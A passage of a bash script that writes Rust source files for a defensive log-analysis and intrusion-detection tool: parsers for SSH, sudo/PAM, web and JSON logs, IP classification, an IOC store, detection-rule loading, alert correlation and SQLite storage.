    if let Some(caps) = failed_re.captures(&ev.raw_message) {
        ev.service.get_or_insert_with(|| "sshd".to_string());
        ev.user = caps.name("user").map(|m| m.as_str().to_string());
        ev.src_ip = caps.name("ip").map(|m| m.as_str().to_string());
        ev.src_port = caps.name("port").and_then(|m| m.as_str().parse().ok());
        ev.action = Some("ssh_login_failed".to_string());
        ev.outcome = Some(Outcome::Failure);
        ev.tags.push("auth".to_string());
        return true;
    }
    let accepted_re = SSH_ACCEPTED.get_or_init(|| {
        Regex::new(r"(?i)Accepted (?:password|publickey) for (?P<user>\S+) from (?P<ip>\d{1,3}(?:\.\d{1,3}){3}) port (?P<port>\d+)").expect("valid SSH_ACCEPTED regex")
    });
    if let Some(caps) = accepted_re.captures(&ev.raw_message) {
        ev.service.get_or_insert_with(|| "sshd".to_string());
        ev.user = caps.name("user").map(|m| m.as_str().to_string());
        ev.src_ip = caps.name("ip").map(|m| m.as_str().to_string());
        ev.src_port = caps.name("port").and_then(|m| m.as_str().parse().ok());
        ev.action = Some("ssh_login_accepted".to_string());
        ev.outcome = Some(Outcome::Success);
        ev.tags.push("auth".to_string());
        return true;
    }
    let invalid_re = SSH_INVALID_USER.get_or_init(|| {
        Regex::new(r"(?i)Invalid user (?P<user>\S+) from (?P<ip>\d{1,3}(?:\.\d{1,3}){3}) port (?P<port>\d+)").expect("valid SSH_INVALID_USER regex")
    });
    if let Some(caps) = invalid_re.captures(&ev.raw_message) {
        ev.service.get_or_insert_with(|| "sshd".to_string());
        ev.user = caps.name("user").map(|m| m.as_str().to_string());
        ev.src_ip = caps.name("ip").map(|m| m.as_str().to_string());
        ev.src_port = caps.name("port").and_then(|m| m.as_str().parse().ok());
        ev.action = Some("ssh_invalid_user".to_string());
        ev.outcome = Some(Outcome::Failure);
        ev.tags.push("auth".to_string());
        return true;
    }
    false
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/parser/sudo_pam.rs"
use crate::models::{CanonicalEvent, Outcome};
use regex::Regex;
use std::sync::OnceLock;

static SUDO_CMD: OnceLock<Regex> = OnceLock::new();
static PAM_SESSION: OnceLock<Regex> = OnceLock::new();
static PAM_FAIL: OnceLock<Regex> = OnceLock::new();

pub fn parse(ev: &mut CanonicalEvent) -> bool {
    let cmd_re = SUDO_CMD.get_or_init(|| {
        Regex::new(r"(?i)(?:(?P<user>[a-zA-Z0-9._-]+)\s*:.*)?COMMAND=(?P<cmd>.+)$").expect("valid SUDO_CMD regex")
    });
    if ev.raw_message.contains("COMMAND=") {
        if let Some(caps) = cmd_re.captures(&ev.raw_message) {
            ev.service.get_or_insert_with(|| "sudo".to_string());
            ev.user = caps.name("user").map(|m| m.as_str().to_string());
            ev.action = Some("sudo_exec".to_string());
            ev.outcome = Some(Outcome::Success);
            ev.tags.push("privesc".to_string());
            return true;
        }
    }
    let session_re = PAM_SESSION.get_or_init(|| {
        Regex::new(r"(?i)pam_unix\(sudo:session\): session opened for user (?P<target>\S+)").expect("valid PAM_SESSION regex")
    });
    if let Some(caps) = session_re.captures(&ev.raw_message) {
        ev.service.get_or_insert_with(|| "sudo".to_string());
        ev.user = caps.name("target").map(|m| m.as_str().to_string());
        ev.action = Some("sudo_session_opened".to_string());
        ev.outcome = Some(Outcome::Success);
        ev.tags.push("privesc".to_string());
        return true;
    }
    let fail_re = PAM_FAIL.get_or_init(|| {
        Regex::new(r"(?i)authentication failure.*(?:user=(?P<user>\S+))?").expect("valid PAM_FAIL regex")
    });
    if ev.raw_message.to_lowercase().contains("authentication failure") {
        if let Some(caps) = fail_re.captures(&ev.raw_message) {
            ev.user = caps.name("user").map(|m| m.as_str().to_string());
            ev.action = Some("pam_auth_failure".to_string());
            ev.outcome = Some(Outcome::Failure);
            ev.tags.push("auth".to_string());
            return true;
        }
    }
    false
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/parser/web_combined.rs"
use crate::models::{CanonicalEvent, Outcome};
use regex::Regex;
use std::sync::OnceLock;

static WEB_RE: OnceLock<Regex> = OnceLock::new();

pub fn parse(ev: &mut CanonicalEvent) -> bool {
    let re = WEB_RE.get_or_init(|| {
        Regex::new(r#"^(?P<ip>\d{1,3}(?:\.\d{1,3}){3})\s+\S+\s+(?P<user>\S+)\s+\[[^\]]+\]\s+"(?P<method>[A-Z]+)\s+(?P<path>\S+)\s+HTTP/[\d.]+"\s+(?P<status>\d{3})(?:\s+\d+\s+"[^"]*"\s+"(?P<ua>[^"]*)")?"#).expect("valid WEB_RE regex")
    });
    let Some(caps) = re.captures(&ev.raw_message) else { return false; };
    ev.service.get_or_insert_with(|| "http".to_string());
    ev.src_ip = caps.name("ip").map(|m| m.as_str().to_string());
    ev.user = caps.name("user").map(|m| m.as_str()).filter(|u| *u != "-").map(String::from);
    ev.http_method = caps.name("method").map(|m| m.as_str().to_string());
    ev.http_path = caps.name("path").map(|m| double_url_decode(m.as_str()));
    ev.http_status = caps.name("status").and_then(|m| m.as_str().parse().ok());
    ev.http_user_agent = caps.name("ua").map(|m| m.as_str().to_string());
    ev.action = Some("http_request".to_string());
    ev.outcome = Some(match ev.http_status {
        Some(s) if s >= 400 => Outcome::Failure,
        Some(_) => Outcome::Success,
        None => Outcome::Unknown,
    });
    ev.tags.push("web".to_string());
    true
}

fn double_url_decode(input: &str) -> String {
    let first = urlencoding::decode(input).map(|c| c.into_owned()).unwrap_or_else(|_| input.to_string());
    urlencoding::decode(&first).map(|c| c.into_owned()).unwrap_or(first)
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/parser/json_log.rs"
use crate::models::CanonicalEvent;
use serde_json::Value;

pub fn parse(ev: &mut CanonicalEvent) -> bool {
    let Ok(v) = serde_json::from_str::<Value>(&ev.raw_message) else { return false; };
    let Some(obj) = v.as_object() else { return false; };
    ev.src_ip = pick_str(obj, &["src_ip", "ip", "client_ip", "remote_addr"]);
    ev.user = pick_str(obj, &["user", "username", "actor"]);
    ev.service = ev.service.take().or_else(|| pick_str(obj, &["service", "app", "logger"]));
    ev.action = pick_str(obj, &["action", "event"]);
    ev.http_status = ["status", "status_code", "code"]
        .iter()
        .find_map(|k| obj.get(*k).and_then(Value::as_u64))
        .map(|n| n as u16);
    ev.tags.push("json".to_string());
    true
}

fn pick_str(obj: &serde_json::Map<String, Value>, keys: &[&str]) -> Option<String> {
    keys.iter().find_map(|k| obj.get(*k).and_then(Value::as_str)).map(String::from)
}
EOF

# 9. src/intel/*
cat << 'EOF' > "$PROJECT_DIR/src/intel/mod.rs"
pub mod cidr;
pub mod ioc_store;
pub use cidr::classify_ip;
pub use ioc_store::IocStore;
EOF

cat << 'EOF' > "$PROJECT_DIR/src/intel/cidr.rs"
use std::net::IpAddr;

pub fn classify_ip(ip_str: &str) -> String {
    let Ok(addr) = ip_str.parse::<IpAddr>() else { return "UNKNOWN".to_string(); };
    match addr {
        IpAddr::V4(v4) => {
            if v4.is_loopback() { "LOOPBACK".to_string() }
            else if v4.is_private() { "INTERNAL_RFC1918".to_string() }
            else if v4.is_link_local() { "LINK_LOCAL".to_string() }
            else if v4.is_multicast() { "MULTICAST".to_string() }
            else if v4.is_documentation() { "TEST_NET_SIMULATED".to_string() }
            else {
                let o = v4.octets();
                if o[0] == 100 && (64..=127).contains(&o[1]) { "CGNAT".to_string() }
                else { "PUBLIC_WAN".to_string() }
            }
        }
        IpAddr::V6(v6) => {
            if v6.is_loopback() { "LOOPBACK".to_string() }
            else if v6.is_multicast() { "MULTICAST".to_string() }
            else {
                let seg0 = v6.segments()[0];
                if (seg0 & 0xfe00) == 0xfc00 { "INTERNAL_ULA".to_string() }
                else if (seg0 & 0xffc0) == 0xfe80 { "LINK_LOCAL".to_string() }
                else { "PUBLIC_WAN".to_string() }
            }
        }
    }
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/intel/ioc_store.rs"
use crate::error::Result;
use crate::intel::classify_ip;
use crate::models::{CanonicalEvent, IpContext};
use serde::{Deserialize, Serialize};
use std::collections::{HashMap, HashSet};
use std::fs;
use std::path::Path;
use tracing::{info, warn};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct IocEntry {
    pub indicator: String,
    pub ioc_type: String,
    pub reputation: String,
    pub category: String,
    pub confidence: u8,
}

#[derive(Debug, Default, Clone)]
pub struct IocStore {
    ip_iocs: HashMap<String, IocEntry>,
    user_iocs: HashMap<String, IocEntry>,
    ua_iocs: Vec<IocEntry>,
    allowlisted_ips: HashSet<String>,
}

impl IocStore {
    pub fn load<P: AsRef<Path>>(intel_path: P, allowlist_path: P) -> Result<Self> {
        let mut store = Self::default();
        if intel_path.as_ref().exists() {
            let raw = fs::read_to_string(intel_path.as_ref())?;
            let entries: Vec<IocEntry> = serde_json::from_str(&raw)?;
            for entry in entries {
                match entry.ioc_type.to_lowercase().as_str() {
                    "ip" => { store.ip_iocs.insert(entry.indicator.clone(), entry); }
                    "user" => { store.user_iocs.insert(entry.indicator.to_lowercase(), entry); }
                    "user_agent" | "ua" => { store.ua_iocs.push(entry); }
                    _ => {}
                }
            }
            info!(ips = store.ip_iocs.len(), users = store.user_iocs.len(), uas = store.ua_iocs.len(), "Loaded threat intelligence IOCs");
        } else {
            warn!(path = %intel_path.as_ref().display(), "Threat intel file not found; starting empty");
        }
        if allowlist_path.as_ref().exists() {
            let raw = fs::read_to_string(allowlist_path.as_ref())?;
            let ips: Vec<String> = serde_json::from_str(&raw)?;
            for ip in ips { store.allowlisted_ips.insert(ip); }
            info!(count = store.allowlisted_ips.len(), "Loaded allowlisted IPs");
        }
        Ok(store)
    }
    pub fn is_allowlisted(&self, ip: &str) -> bool {
        self.allowlisted_ips.contains(ip)
    }
    pub fn enrich_event(&self, event: &CanonicalEvent) -> Option<IpContext> {
        let ip = event.src_ip.as_deref()?;
        let scope = classify_ip(ip);
        if let Some(ioc) = self.ip_iocs.get(ip) {
            return Some(IpContext { ip: ip.to_string(), scope, ioc_label: Some(format!("{} ({})", ioc.category, ioc.reputation)), ioc_confidence: Some(ioc.confidence) });
        }
        if let Some(ua) = event.http_user_agent.as_deref() {
            let ua_lower = ua.to_lowercase();
            for ioc in &self.ua_iocs {
                if ua_lower.contains(&ioc.indicator.to_lowercase()) {
                    return Some(IpContext { ip: ip.to_string(), scope, ioc_label: Some(format!("UA: {} ({})", ioc.indicator, ioc.category)), ioc_confidence: Some(ioc.confidence) });
                }
            }
        }
        if let Some(user) = event.user.as_deref() {
            if let Some(ioc) = self.user_iocs.get(&user.to_lowercase()) {
                return Some(IpContext { ip: ip.to_string(), scope, ioc_label: Some(format!("User: {} ({})", user, ioc.category)), ioc_confidence: Some(ioc.confidence) });
            }
        }
        Some(IpContext { ip: ip.to_string(), scope, ioc_label: None, ioc_confidence: None })
    }
}
EOF

# 10. src/engine/*
cat << 'EOF' > "$PROJECT_DIR/src/engine/rule_loader.rs"
use crate::error::{Result, SentinelError};
use crate::models::RuleDefinition;
use regex::Regex;
use std::fs;
use std::path::Path;
use tracing::info;

#[derive(Debug, Clone)]
pub struct CompiledRule {
    pub def: RuleDefinition,
    pub regex: Regex,
}

impl CompiledRule {
    pub fn compile(def: RuleDefinition) -> Result<Self> {
        let regex = Regex::new(&def.pattern).map_err(|source| SentinelError::InvalidRegex { rule_id: def.id.clone(), source })?;
        Ok(Self { def, regex })
    }
}

pub fn load_rules_dir<P: AsRef<Path>>(rules_dir: P) -> Result<Vec<CompiledRule>> {
    let dir = rules_dir.as_ref();
    if !dir.exists() {
        return Err(SentinelError::RuleValidation(format!("Rules directory '{}' does not exist", dir.display())));
    }
    let mut compiled = Vec::new();
    let mut entries: Vec<_> = fs::read_dir(dir)?
        .filter_map(|e| e.ok())
        .filter(|e| e.path().extension().and_then(|s| s.to_str()) == Some("json"))
        .collect();
    entries.sort_by_key(|e| e.path());
    for entry in entries {
        let content = fs::read_to_string(entry.path())?;
        let defs: Vec<RuleDefinition> = serde_json::from_str(&content)?;
        for def in defs {
            compiled.push(CompiledRule::compile(def)?);
        }
    }
    info!(count = compiled.len(), dir = %dir.display(), "Loaded and compiled detection rules");
    Ok(compiled)
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/engine/window.rs"
use chrono::{DateTime, Utc};
use std::collections::{HashMap, VecDeque};

#[derive(Debug)]
pub struct SlidingWindowTracker {
    buckets: HashMap<(String, String), VecDeque<DateTime<Utc>>>,
    max_keys: usize,
}

impl SlidingWindowTracker {
    pub fn new(max_keys: usize) -> Self {
        Self { buckets: HashMap::new(), max_keys }
    }
    pub fn record_and_count(&mut self, rule_id: &str, actor: &str, now: DateTime<Utc>, window_secs: i64) -> usize {
        if self.buckets.len() >= self.max_keys {
            if let Some(first_key) = self.buckets.keys().next().cloned() {
                self.buckets.remove(&first_key);
            }
        }
        let key = (rule_id.to_string(), actor.to_string());
        let deque = self.buckets.entry(key).or_default();
        while let Some(&front) = deque.front() {
            if (now - front).num_seconds() > window_secs { deque.pop_front(); } else { break; }
        }
        deque.push_back(now);
        deque.len()
    }
    pub fn reset(&mut self, rule_id: &str, actor: &str) {
        self.buckets.remove(&(rule_id.to_string(), actor.to_string()));
    }
    pub fn gc(&mut self, now: DateTime<Utc>, max_age_secs: i64) {
        self.buckets.retain(|_, deque| {
            while let Some(&front) = deque.front() {
                if (now - front).num_seconds() > max_age_secs { deque.pop_front(); } else { break; }
            }
            !deque.is_empty()
        });
    }
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/engine/dedup.rs"
use chrono::{DateTime, Utc};
use std::collections::HashMap;

#[derive(Debug, Default)]
pub struct CooldownTracker {
    last_fired: HashMap<(String, String), DateTime<Utc>>,
}

impl CooldownTracker {
    pub fn new() -> Self { Self::default() }
    pub fn should_fire(&mut self, rule_id: &str, actor: &str, now: DateTime<Utc>, cooldown_secs: i64) -> bool {
        if cooldown_secs <= 0 { return true; }
        let key = (rule_id.to_string(), actor.to_string());
        if let Some(&prev) = self.last_fired.get(&key) {
            if (now - prev).num_seconds() < cooldown_secs { return false; }
        }
        self.last_fired.insert(key, now);
        true
    }
    pub fn gc(&mut self, now: DateTime<Utc>, max_age_secs: i64) {
        self.last_fired.retain(|_, ts| (now - *ts).num_seconds() <= max_age_secs);
    }
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/engine/correlator.rs"
use crate::models::{IncidentCase, IncidentStatus, Severity};
use chrono::{DateTime, Utc};
use std::collections::{HashMap, HashSet};

#[derive(Debug)]
struct ActorTimeline {
    incident_id: Option<String>,
    tactics: HashSet<String>,
    alert_count: u32,
    max_severity: Severity,
    first_seen: DateTime<Utc>,
    last_seen: DateTime<Utc>,
    user: Option<String>,
}

#[derive(Debug)]
pub struct KillChainCorrelator {
    timelines: HashMap<String, ActorTimeline>,
    ttl_secs: i64,
    seq: u64,
}

impl KillChainCorrelator {
    pub fn new(ttl_secs: i64) -> Self {
        Self { timelines: HashMap::new(), ttl_secs, seq: 1 }
    }
    pub fn correlate(&mut self, actor_ip: &str, user: Option<&str>, tactic: &str, severity: Severity, now: DateTime<Utc>) -> Option<IncidentCase> {
        let entry = self.timelines.entry(actor_ip.to_string()).or_insert_with(|| ActorTimeline {
            incident_id: None, tactics: HashSet::new(), alert_count: 0, max_severity: severity, first_seen: now, last_seen: now, user: user.map(String::from),
        });
        if (now - entry.last_seen).num_seconds() > self.ttl_secs {
            entry.incident_id = None; entry.tactics.clear(); entry.alert_count = 0; entry.max_severity = severity; entry.first_seen = now;
        }
        entry.tactics.insert(tactic.to_string());
        entry.alert_count += 1;
        entry.last_seen = now;
        entry.max_severity = entry.max_severity.max(severity);
        if entry.user.is_none() { entry.user = user.map(String::from); }
        if entry.tactics.len() < 2 { return None; }

        let inc_id = entry.incident_id.get_or_insert_with(|| {
            let id = format!("INC-{}-{:04}", now.format("%Y%m%d"), self.seq);
            self.seq += 1;
            id
        });
        let elevated_sev = entry.max_severity.elevate();
        let risk_score = (elevated_sev.base_score() as usize + entry.tactics.len() * 5).min(100) as u8;
        let mut tactics: Vec<String> = entry.tactics.iter().cloned().collect();
        tactics.sort();

        Some(IncidentCase {
            id: inc_id.clone(),
            title: format!("Multi-Stage Attack from {}", actor_ip),
            severity: elevated_sev,
            risk_score,
            status: IncidentStatus::Open,
            primary_actor_ip: Some(actor_ip.to_string()),
            primary_user: entry.user.clone(),
            tactics,
            alert_count: entry.alert_count,
            first_seen: entry.first_seen,
            last_seen: entry.last_seen,
            summary: Some(format!("Correlated {} alerts across {} MITRE ATT&CK tactics within {}s window.", entry.alert_count, entry.tactics.len(), self.ttl_secs)),
            updated_at: now,
        })
    }
    pub fn gc(&mut self, now: DateTime<Utc>) {
        self.timelines.retain(|_, tl| (now - tl.last_seen).num_seconds() <= self.ttl_secs);
    }
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/engine/mod.rs"
pub mod correlator;
pub mod dedup;
pub mod rule_loader;
pub mod window;

use crate::config::EngineConfig;
use crate::engine::correlator::KillChainCorrelator;
use crate::engine::dedup::CooldownTracker;
use crate::engine::rule_loader::CompiledRule;
use crate::engine::window::SlidingWindowTracker;
use crate::intel::IocStore;
use crate::models::{AlertStatus, CanonicalEvent, IncidentCase, SecurityAlert};
use chrono::Utc;
use std::collections::HashMap;
use std::sync::Arc;
use tokio::sync::RwLock;
use uuid::Uuid;

pub struct DetectionEngine {
    rules: Arc<RwLock<Vec<CompiledRule>>>,
    intel: Arc<RwLock<IocStore>>,
    windows: SlidingWindowTracker,
    dedup: CooldownTracker,
    correlator: KillChainCorrelator,
    prior_hits: HashMap<(String, String), chrono::DateTime<chrono::Utc>>,
    prior_ttl_secs: i64,
}

impl DetectionEngine {
    pub fn new(rules: Arc<RwLock<Vec<CompiledRule>>>, intel: Arc<RwLock<IocStore>>, cfg: &EngineConfig) -> Self {
        Self {
            rules, intel,
            windows: SlidingWindowTracker::new(cfg.max_tracked_windows),
            dedup: CooldownTracker::new(),
            correlator: KillChainCorrelator::new(cfg.correlation_ttl_secs),
            prior_hits: HashMap::new(),
            prior_ttl_secs: cfg.correlation_ttl_secs,
        }
    }

    pub async fn process_event(&mut self, event: &CanonicalEvent) -> (Vec<SecurityAlert>, Vec<IncidentCase>) {
        let now = Utc::now();
        let intel = self.intel.read().await;
        if let Some(ip) = event.src_ip.as_deref() {
            if intel.is_allowlisted(ip) { return (Vec::new(), Vec::new()); }
        }
        let ip_ctx = intel.enrich_event(event);
        drop(intel);

        let actor_key = event.src_ip.clone().or_else(|| event.user.clone()).unwrap_or_else(|| event.host.clone());
        let rules_guard = self.rules.read().await;
        let mut generated_alerts = Vec::new();
        let mut updated_incidents = Vec::new();

        for rule in rules_guard.iter() {
            if !rule.def.enabled { continue; }
            let matched = rule.regex.is_match(&event.raw_message)
                || event.http_path.as_deref().map(|p| rule.regex.is_match(p)).unwrap_or(false);
            if !matched { continue; }

            if let Some(ref req_id) = rule.def.requires_prior_rule {
                let key = (req_id.clone(), actor_key.clone());
                let valid = self.prior_hits.get(&key).map(|ts| (now - *ts).num_seconds() <= self.prior_ttl_secs).unwrap_or(false);
                if !valid { continue; }
            }

            let hit_count = self.windows.record_and_count(&rule.def.id, &actor_key, now, rule.def.window_secs);
            if hit_count < rule.def.threshold { continue; }
            if !self.dedup.should_fire(&rule.def.id, &actor_key, now, rule.def.cooldown_secs) { continue; }

            self.windows.reset(&rule.def.id, &actor_key);
            self.prior_hits.insert((rule.def.id.clone(), actor_key.clone()), now);

            let base_severity = rule.def.severity;
            let mut final_severity = base_severity;
            let mut risk_score = base_severity.base_score();
            if let Some(ref ctx) = ip_ctx {
                if ctx.ioc_label.is_some() {
                    final_severity = final_severity.elevate();
                    risk_score = risk_score.saturating_add(15).min(100);
                }
                if ctx.scope == "PUBLIC_WAN" {
                    risk_score = risk_score.saturating_add(5).min(100);
                }
            }

            let incident = self.correlator.correlate(&actor_key, event.user.as_deref(), &rule.def.mitre.tactic, final_severity, now);
            let incident_id = if let Some(ref inc) = incident {
                final_severity = final_severity.max(inc.severity);
                risk_score = risk_score.max(inc.risk_score);
                let inc_id = inc.id.clone();
                updated_incidents.push(inc.clone());
                Some(inc_id)
            } else { None };

            generated_alerts.push(SecurityAlert {
                id: None,
                uuid: Uuid::new_v4().to_string(),
                event_id: event.event_id.clone(),
                timestamp: event.timestamp,
                rule_id: rule.def.id.clone(),
                rule_name: rule.def.name.clone(),
                severity: final_severity,
                base_severity,
                risk_score,
                mitre_tactic: rule.def.mitre.tactic.clone(),
                mitre_id: rule.def.mitre.technique_id.clone(),
                src_ip: event.src_ip.clone(),
                ip_scope: ip_ctx.as_ref().map(|c| c.scope.clone()),
                ioc_label: ip_ctx.as_ref().and_then(|c| c.ioc_label.clone()),
                user: event.user.clone(),
                source_name: event.source_name.clone(),
                hit_count: hit_count as u32,
                incident_id,
                status: AlertStatus::New,
                assignee: None,
                analyst_notes: None,
                raw_log: event.raw_message.clone(),
                updated_at: now,
            });
        }
        (generated_alerts, updated_incidents)
    }

    pub fn run_gc(&mut self) {
        let now = Utc::now();
        self.windows.gc(now, 600);
        self.dedup.gc(now, 600);
        self.correlator.gc(now);
        self.prior_hits.retain(|_, ts| (now - *ts).num_seconds() <= self.prior_ttl_secs);
    }
}
EOF

# 11. src/storage/*
cat << 'EOF' > "$PROJECT_DIR/src/storage/mod.rs"
pub mod alerts_repo;
pub mod db;
pub mod events_repo;
pub mod incidents_repo;
pub use db::Database;
EOF

cat << 'EOF' > "$PROJECT_DIR/src/storage/db.rs"
use crate::error::Result;
use rusqlite::Connection;
use std::fs;
use std::path::Path;
use std::sync::{Arc, Mutex};
use tracing::info;

#[derive(Clone)]
pub struct Database {
    conn: Arc<Mutex<Connection>>,
}

impl Database {
    pub fn open<P: AsRef<Path>>(db_path: P) -> Result<Self> {
        if let Some(parent) = db_path.as_ref().parent() {
            fs::create_dir_all(parent)?;
        }
        let conn = Connection::open(db_path.as_ref())?;
        conn.execute_batch(include_str!("../../migrations/001_init.sql"))?;
        info!(path = %db_path.as_ref().display(), "SQLite WAL database initialized");
        Ok(Self { conn: Arc::new(Mutex::new(conn)) })
    }
    #[allow(dead_code)]
    pub fn open_in_memory() -> Result<Self> {
        let conn = Connection::open_in_memory()?;
        conn.execute_batch(include_str!("../../migrations/001_init.sql"))?;
        Ok(Self { conn: Arc::new(Mutex::new(conn)) })
    }
    pub fn conn(&self) -> std::sync::MutexGuard<'_, Connection> {
        self.conn.lock().expect("sqlite mutex poisoned")
    }
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/storage/events_repo.rs"
use crate::error::Result;
use crate::models::CanonicalEvent;
use crate::storage::Database;
use rusqlite::params;

pub fn insert_event(db: &Database, ev: &CanonicalEvent) -> Result<()> {
    let conn = db.conn();
    conn.execute(
        "INSERT OR IGNORE INTO events (id, timestamp, ingested_at, host, source_type, source_name, service, src_ip, src_port, user, action, outcome, http_method, http_path, http_status, raw_message, raw_sha256) VALUES (?1,?2,?3,?4,?5,?6,?7,?8,?9,?10,?11,?12,?13,?14,?15,?16,?17)",
        params![
            ev.event_id, ev.timestamp.to_rfc3339(), ev.ingested_at.to_rfc3339(), ev.host,
            format!("{}", ev.source_type), ev.source_name, ev.service, ev.src_ip, ev.src_port,
            ev.user, ev.action, ev.outcome.map(|o| format!("{:?}", o)), ev.http_method,
            ev.http_path, ev.http_status, ev.raw_message, ev.raw_sha256,
        ],
    )?;
    Ok(())
}

pub fn count_events(db: &Database) -> Result<u64> {
    let conn = db.conn();
    let count: i64 = conn.query_row("SELECT COUNT(*) FROM events", [], |r| r.get(0))?;
    Ok(count as u64)
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/storage/alerts_repo.rs"
use crate::error::Result;
use crate::models::{AlertStatus, SecurityAlert, Severity};
use crate::storage::Database;
use chrono::{DateTime, Utc};
use rusqlite::params;

pub fn insert_alert(db: &Database, alert: &mut SecurityAlert) -> Result<i64> {
    let conn = db.conn();
    conn.execute(
        "INSERT INTO alerts (uuid, event_id, timestamp, rule_id, rule_name, severity, base_severity, risk_score, mitre_tactic, mitre_id, src_ip, ip_scope, ioc_label, user, source_name, hit_count, incident_id, status, assignee, analyst_notes, raw_log, updated_at) VALUES (?1,?2,?3,?4,?5,?6,?7,?8,?9,?10,?11,?12,?13,?14,?15,?16,?17,?18,?19,?20,?21,?22)",
        params![
            alert.uuid, alert.event_id, alert.timestamp.to_rfc3339(), alert.rule_id, alert.rule_name,
            alert.severity.to_string(), alert.base_severity.to_string(), alert.risk_score,
            alert.mitre_tactic, alert.mitre_id, alert.src_ip, alert.ip_scope, alert.ioc_label,
            alert.user, alert.source_name, alert.hit_count, alert.incident_id, alert.status.to_string(),
            alert.assignee, alert.analyst_notes, alert.raw_log, alert.updated_at.to_rfc3339(),
        ],
    )?;
    let id = conn.last_insert_rowid();
    alert.id = Some(id);
    Ok(id)
}

pub fn list_recent_alerts(db: &Database, limit: usize) -> Result<Vec<SecurityAlert>> {
    let conn = db.conn();
    let mut stmt = conn.prepare("SELECT id, uuid, event_id, timestamp, rule_id, rule_name, severity, base_severity, risk_score, mitre_tactic, mitre_id, src_ip, ip_scope, ioc_label, user, source_name, hit_count, incident_id, status, assignee, analyst_notes, raw_log, updated_at FROM alerts ORDER BY id DESC LIMIT ?1")?;
    let rows = stmt.query_map(params![limit as i64], |r| {
        let parse_ts = |s: String| DateTime::parse_from_rfc3339(&s).map(|dt| dt.with_timezone(&Utc)).unwrap_or_else(|_| Utc::now());
        let parse_sev = |s: String| match s.as_str() { "CRITICAL" => Severity::Critical, "HIGH" => Severity::High, "MEDIUM" => Severity::Medium, _ => Severity::Low };
        let parse_status = |s: String| match s.as_str() { "IN_PROGRESS" => AlertStatus::InProgress, "RESOLVED" => AlertStatus::Resolved, "FALSE_POSITIVE" => AlertStatus::FalsePositive, _ => AlertStatus::New };
        Ok(SecurityAlert {
            id: Some(r.get(0)?), uuid: r.get(1)?, event_id: r.get(2)?, timestamp: parse_ts(r.get(3)?),
            rule_id: r.get(4)?, rule_name: r.get(5)?, severity: parse_sev(r.get(6)?), base_severity: parse_sev(r.get(7)?),
            risk_score: r.get(8)?, mitre_tactic: r.get::<_, Option<String>>(9)?.unwrap_or_default(),
            mitre_id: r.get::<_, Option<String>>(10)?.unwrap_or_default(), src_ip: r.get(11)?, ip_scope: r.get(12)?,
            ioc_label: r.get(13)?, user: r.get(14)?, source_name: r.get::<_, Option<String>>(15)?.unwrap_or_default(),
            hit_count: r.get(16)?, incident_id: r.get(17)?, status: parse_status(r.get(18)?), assignee: r.get(19)?,
            analyst_notes: r.get(20)?, raw_log: r.get(21)?, updated_at: parse_ts(r.get(22)?),
        })
    })?;
    let mut out = Vec::new();
    for row in rows { out.push(row?); }
    Ok(out)
}

pub fn update_alert_triage(db: &Database, id: i64, status: Option<AlertStatus>, assignee: Option<String>, notes: Option<String>) -> Result<()> {
    let conn = db.conn();
    let now = Utc::now().to_rfc3339();
    if let Some(st) = status {
        conn.execute("UPDATE alerts SET status = ?1, updated_at = ?2 WHERE id = ?3", params![st.to_string(), now, id])?;
    }
    if let Some(a) = assignee {
        conn.execute("UPDATE alerts SET assignee = ?1, updated_at = ?2 WHERE id = ?3", params![a, now, id])?;
    }
    if let Some(n) = notes {
        conn.execute("UPDATE alerts SET analyst_notes = ?1, updated_at = ?2 WHERE id = ?3", params![n, now, id])?;
    }
    Ok(())
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/storage/incidents_repo.rs"
use crate::error::Result;
use crate::models::{IncidentCase, IncidentStatus, Severity};
use crate::storage::Database;
use chrono::{DateTime, Utc};
use rusqlite::params;

pub fn upsert_incident(db: &Database, inc: &IncidentCase) -> Result<()> {
    let conn = db.conn();
    let tactics_json = serde_json::to_string(&inc.tactics)?;
    conn.execute(
        "INSERT INTO incidents (id, title, severity, risk_score, status, primary_actor_ip, primary_user, tactics_json, alert_count, first_seen, last_seen, summary, updated_at) VALUES (?1,?2,?3,?4,?5,?6,?7,?8,?9,?10,?11,?12,?13) ON CONFLICT(id) DO UPDATE SET severity=excluded.severity, risk_score=excluded.risk_score, tactics_json=excluded.tactics_json, alert_count=excluded.alert_count, last_seen=excluded.last_seen, summary=excluded.summary, updated_at=excluded.updated_at",
        params![
            inc.id, inc.title, inc.severity.to_string(), inc.risk_score, format!("{:?}", inc.status).to_uppercase(),
            inc.primary_actor_ip, inc.primary_user, tactics_json, inc.alert_count,
            inc.first_seen.to_rfc3339(), inc.last_seen.to_rfc3339(), inc.summary, inc.updated_at.to_rfc3339(),
        ],
    )?;
    Ok(())
}

pub fn list_incidents(db: &Database) -> Result<Vec<IncidentCase>> {
    let conn = db.conn();
    let mut stmt = conn.prepare("SELECT id, title, severity, risk_score, status, primary_actor_ip, primary_user, tactics_json, alert_count, first_seen, last_seen, summary, updated_at FROM incidents ORDER BY last_seen DESC")?;
    let rows = stmt.query_map([], |r| {
        let parse_ts = |s: String| DateTime::parse_from_rfc3339(&s).map(|dt| dt.with_timezone(&Utc)).unwrap_or_else(|_| Utc::now());
        let parse_sev = |s: String| match s.as_str() { "CRITICAL" => Severity::Critical, "HIGH" => Severity::High, "MEDIUM" => Severity::Medium, _ => Severity::Low };
        let parse_status = |s: String| match s.as_str() { "INVESTIGATING" => IncidentStatus::Investigating, "CONTAINED" => IncidentStatus::Contained, "CLOSED" => IncidentStatus::Closed, _ => IncidentStatus::Open };
        let tactics_json: String = r.get(7)?;
        let tactics: Vec<String> = serde_json::from_str(&tactics_json).unwrap_or_default();
        Ok(IncidentCase {
            id: r.get(0)?, title: r.get(1)?, severity: parse_sev(r.get(2)?), risk_score: r.get(3)?,
            status: parse_status(r.get(4)?), primary_actor_ip: r.get(5)?, primary_user: r.get(6)?,
            tactics, alert_count: r.get(8)?, first_seen: parse_ts(r.get(9)?), last_seen: parse_ts(r.get(10)?),
